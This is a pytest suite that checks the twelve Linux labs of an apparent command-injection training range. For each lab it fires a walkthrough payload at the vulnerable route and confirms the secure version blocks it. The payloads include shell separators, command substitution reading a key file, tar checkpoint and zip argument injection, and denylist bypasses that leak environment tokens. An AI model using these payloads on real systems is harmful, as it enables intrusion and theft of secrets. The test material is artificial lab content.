"""Every Linux lab, end to end, through the real NexaOps routes.

For each lab the test:
  1. resets the lab from the Academy in vulnerable mode,
  2. checks the business feature works for legitimate input,
  3. sends the walkthrough payload and waits until the agent reports the lab solved,
  4. switches to the secure implementation, resets, replays the payload and checks that the
     lab is NOT solved while the feature still works,
  5. leaves the lab reset in vulnerable mode.

Completion is decided by the agents from observed behaviour (audit wrappers, marker files,
served files, returned secrets, job state, timing). The tests never grade payload strings.
"""
from __future__ import annotations

import time

import pytest

from conftest import console_text, png_bytes

PERIOD = {"report_type": "availability", "period_from": "2026-11-01", "period_to": "2026-11-30"}


def _secure_then_restore(academy, lab_id, replay, still_works=None, settle=None):
    academy.fresh(lab_id, "secure")
    try:
        before = academy.status(lab_id).get("operations") or 0
        replay()
        if settle:
            settle(before)
        state = academy.status(lab_id)
        assert not state["agent_solved"], f"{lab_id}: secure implementation was exploited: {state['evidence']}"
        if still_works:
            still_works()
    finally:
        academy.fresh(lab_id, "vulnerable")


# ---------------------------------------------------------------- 1 basic diagnostics
def test_lab01_diagnostics_separators(operator, academy):
    lab = "basic-diagnostics-separators"
    academy.fresh(lab)

    def run(target):
        r = operator.post("/monitoring/diagnostics", data={"probe": "core", "tool": "ping", "target": target, "count": "1"})
        assert r.status_code == 200
        return console_text(r.text)

    legit = run("app-01.nexaops.internal")
    assert "1 packets transmitted" in legit
    # Reverse DNS of the simulated hosts must not reveal the training setup.
    assert not any(word in legit.lower() for word in ("lab", "osci", "inject", "vulnerab")), legit
    out = run("127.0.0.1; whoami")
    assert "svc-agent" in out
    academy.wait_solved(lab, 10)

    _secure_then_restore(academy, lab, lambda: run("127.0.0.1; whoami"),
                         still_works=lambda: run("db-01.nexaops.internal"))


# ---------------------------------------------------------------- 2 DNS command substitution
def test_lab02_dns_substitution(operator, academy):
    lab = "basic-dns-substitution"
    academy.fresh(lab)

    def lookup(name):
        r = operator.post("/monitoring/dns", data={"hostname": name, "record_type": "A"})
        assert r.status_code == 200
        return r.text

    assert "nexaops.internal" in lookup("mail-01.nexaops.internal")
    assert "invalid characters" in lookup("x; id")            # the denylist is real
    page = lookup("$(cat /srv/agent/conf/resolver.key)")
    assert "nxo-" in console_text(page)
    academy.wait_solved(lab, 10)

    _secure_then_restore(academy, lab, lambda: lookup("$(cat /srv/agent/conf/resolver.key)"),
                         still_works=lambda: lookup("web-01.nexaops.internal"))


# ---------------------------------------------------------------- 3 blind, time-based
def test_lab03_blind_timing(operator, academy):
    lab = "blind-host-monitoring-timing"
    academy.fresh(lab)

    def check(address, port="22"):
        started = time.monotonic()
        r = operator.post("/monitoring/hosts/check", data={"address": address, "port": port})
        assert r.status_code == 200
        return r.text, time.monotonic() - started

    page, _ = check("app-02.nexaops.internal")
    assert "Reachable" in page
    page, elapsed = check("127.0.0.1; sleep 5 #")
    assert elapsed >= 4.5, f"no observable delay ({elapsed:.1f}s)"
    academy.wait_solved(lab, 10)

    def replay():
        _, took = check("127.0.0.1; sleep 5 #")
        assert took < 4, "secure implementation still delayed"

    _secure_then_restore(academy, lab, replay, still_works=lambda: check("app-03.nexaops.internal"))


# ---------------------------------------------------------------- 4 output redirection
def test_lab04_report_redirection(operator, academy):
    lab = "redirect-report-archive"
    academy.fresh(lab)

    def generate(title):
        return operator.post("/reports/generate", data={**PERIOD, "title": title})

    assert generate("November availability").status_code == 200
    generate("Q4'; id > exfil.txt; echo '")
    served = operator.get("/reports/files/exfil.txt")
    assert served.status_code == 200 and "uid=10001" in served.text
    academy.wait_solved(lab, 10)

    def replay():
        generate("Q4'; id > exfil.txt; echo '")
        assert "uid=" not in operator.get("/reports/files/exfil.txt").text

    _secure_then_restore(academy, lab, replay, still_works=lambda: generate("Monthly availability"))


# ---------------------------------------------------------------- 5 file name injection
def test_lab05_image_filename(operator, academy):
    lab = "file-image-filename"
    academy.fresh(lab)
    image = png_bytes()

    def process(name):
        r = operator.post("/files/process", data={"operation": "thumbnail", "width": "128", "height": "128"},
                          files={"file": (name, image, "image/png")})
        assert r.status_code == 200
        return r.text

    process("rack-photo.png")
    process("$(touch nexaops-proof).png")
    academy.wait_solved(lab, 15)

    _secure_then_restore(academy, lab, lambda: process("$(touch nexaops-proof).png"),
                         still_works=lambda: process("cabinet.png"))


# ---------------------------------------------------------------- 6 argument injection (no shell)
def test_lab06_conversion_argument_injection(operator, academy):
    lab = "argument-file-conversion"
    academy.fresh(lab)
    doc = b"host,status\napp-01,up\napp-02,up\n"

    def convert(save_as):
        r = operator.post("/files/convert",
                          data={"folder": "Operations", "target_format": "zip", "compression_level": "6",
                                "save_as": save_as},
                          files={"file": ("capacity-export.csv", doc, "text/csv")})
        assert r.status_code == 200
        return r.text

    convert("capacity-export.zip")
    before = academy.status(lab)["operations"]
    convert("bundle.zip;id")                   # a shell separator alone is inert: no shell involved
    state = academy.wait_operations(lab, before + 1)
    assert not state["agent_solved"]
    convert("bundle.zip -T -TT=id;#")          # an injected zip option runs a command
    academy.wait_solved(lab, 15)

    _secure_then_restore(academy, lab, lambda: convert("bundle.zip -T -TT=id;#"),
                         still_works=lambda: convert("capacity-export.zip"))


# ---------------------------------------------------------------- 7 argument injection via file names
def test_lab07_backup_filenames(operator, academy):
    lab = "argument-backup-filenames"
    academy.fresh(lab)

    def plant():
        operator.upload("Operations", "--checkpoint=1", b"")
        operator.upload("Operations", "--checkpoint-action=exec=sh run.sh", b"")
        operator.upload("Operations", "run.sh", b"hostname\n", "text/x-sh")

    def backup():
        r = operator.post("/backups/1/run", allow_redirects=True)
        assert r.status_code == 200
        return r.text

    backup()                                   # legitimate backup of the Operations share
    plant()
    backup()
    academy.wait_solved(lab, 20)

    def replay():
        plant()
        backup()

    _secure_then_restore(academy, lab, replay)
    backup()                                   # clean share backs up fine again


# ---------------------------------------------------------------- 8 second-order (stored rule, scheduled run)
def test_lab08_second_order_digest(operator, academy):
    lab = "second-order-log-digest"
    academy.fresh(lab)
    payload = "x' /dev/null; whoami; echo '"

    def save_rule():
        r = operator.post("/logs/digests", data={"name": "Auth failures (copy)", "source": "auth",
                                                 "pattern": payload, "severity": "high", "enabled": "on"},
                          allow_redirects=False)
        assert r.status_code in (302, 303)

    save_rule()
    time.sleep(2)
    assert not academy.status(lab)["agent_solved"], "saving the rule must not execute anything"
    ops = academy.status(lab)["operations"] or 0
    assert operator.post("/logs/digests/run", allow_redirects=False).status_code in (302, 303)
    academy.wait_operations(lab, ops + 1, 60)
    academy.wait_solved(lab, 30)

    def replay():
        save_rule()
        operator.post("/logs/digests/run", allow_redirects=False)

    _secure_then_restore(academy, lab, replay,
                         settle=lambda before: academy.wait_operations(lab, before + 1, 60))


# ---------------------------------------------------------------- 9 blind, asynchronous, conditional
def test_lab09_scheduled_port_audit(admin, academy):
    lab = "blind-scheduled-port-audit"
    academy.fresh(lab)

    def create_and_run(targets):
        r = admin.post("/admin/jobs/new", data={"name": "Branch audit", "description": "", "targets": targets,
                                                "ports": "22", "interval_minutes": "1440", "enabled": "on"},
                       allow_redirects=False)
        assert r.status_code in (302, 303), r.text[:300]
        job_path = r.headers["Location"].replace("http://web:8000", "")
        assert admin.post(job_path + "/run", allow_redirects=False).status_code in (302, 303)
        return job_path

    ops = academy.status(lab)["operations"] or 0
    create_and_run("app-01.nexaops.internal;id;exit 3;#")   # executes id, but the run fails -> not done
    academy.wait_operations(lab, ops + 1, 60)
    assert not academy.status(lab)["agent_solved"]
    job = create_and_run("app-01.nexaops.internal;id;#")
    academy.wait_solved(lab, 60)
    for _ in range(15):                          # the run history shows the completion state
        if "Succeeded" in admin.get(job).text:
            break
        time.sleep(1)
    else:
        raise AssertionError("run history does not show Succeeded")

    _secure_then_restore(academy, lab, lambda: create_and_run("app-01.nexaops.internal;id;#"),
                         settle=lambda before: academy.wait_operations(lab, before + 1, 60))


# ---------------------------------------------------------------- 10 bash-specific behaviour
def test_lab10_bash_brace_expansion(admin, operator, academy):
    lab = "env-bash-maintenance"
    academy.fresh(lab)
    assert operator.get("/admin/maintenance", allow_redirects=False).status_code == 403

    def rotate(service):
        r = admin.post("/admin/maintenance", data={"task": "rotate_logs", "service": service, "retention_days": "7"})
        assert r.status_code == 200
        return r.text

    assert "Completed" in rotate("nginx")
    assert "invalid characters" in rotate("nginx; uname -a")
    rotate("nginx;uname;#")                      # runs uname, but without -a: not the objective
    time.sleep(1)
    assert not academy.status(lab)["agent_solved"]
    rotate("nginx;{uname,-a};#")
    academy.wait_solved(lab, 10)

    _secure_then_restore(academy, lab, lambda: rotate("nginx;{uname,-a};#"),
                         still_works=lambda: rotate("postgresql"))


# ---------------------------------------------------------------- 11 POSIX sh (BusyBox ash)
def test_lab11_posix_edge_probe(operator, academy):
    lab = "env-posix-edge-probe"
    academy.fresh(lab)

    def run(target):
        r = operator.post("/monitoring/diagnostics", data={"probe": "edge", "tool": "ping", "target": target, "count": "1"})
        assert r.status_code == 200
        return r.text

    assert "packets transmitted" in console_text(run("edge-gw-pnq.nexaops.internal"))
    assert "invalid characters" in run("127.0.0.1; id")
    run("127.0.0.1\n{id,-u}")                    # bash brace expansion does not exist in ash
    time.sleep(1)
    assert not academy.status(lab)["agent_solved"]
    assert "10001" in console_text(run("127.0.0.1\nid${IFS}-u"))
    academy.wait_solved(lab, 10)

    _secure_then_restore(academy, lab, lambda: run("127.0.0.1\nid${IFS}-u"),
                         still_works=lambda: run("vpn-01.nexaops.internal"))


# ---------------------------------------------------------------- 12 Linux shell behaviour
def test_lab12_linux_log_search(operator, academy):
    lab = "env-linux-log-search"
    academy.fresh(lab)

    def search(keyword):
        r = operator.get("/logs", params={"keyword": keyword, "source": "application", "limit": "50"})
        assert r.status_code == 200
        return r.text

    assert "ERROR" in console_text(search("error")).upper()
    assert "blocked term" in search("error;printenv;#")
    out = console_text(search("error;pr''intenv;#"))
    assert "LOG_SHIPPER_TOKEN=lst-" in out
    academy.wait_solved(lab, 10)

    _secure_then_restore(academy, lab, lambda: search("error;pr''intenv;#"),
                         still_works=lambda: search("timeout"))


def test_windows_lab_reported_unavailable(academy):
    state = academy.status("env-windows-probe")
    assert state["deployed"] is False
    assert state["progress_status"] == "unavailable" or not state["agent_online"]


@pytest.mark.parametrize("lab", ["basic-diagnostics-separators"])
def test_reset_clears_completion(lab, operator, academy):
    academy.fresh(lab)
    operator.post("/monitoring/diagnostics", data={"probe": "core", "tool": "ping", "target": "x; whoami", "count": "1"})
    academy.wait_solved(lab, 10)
    academy.reset(lab)
    assert not academy.status(lab)["agent_solved"]
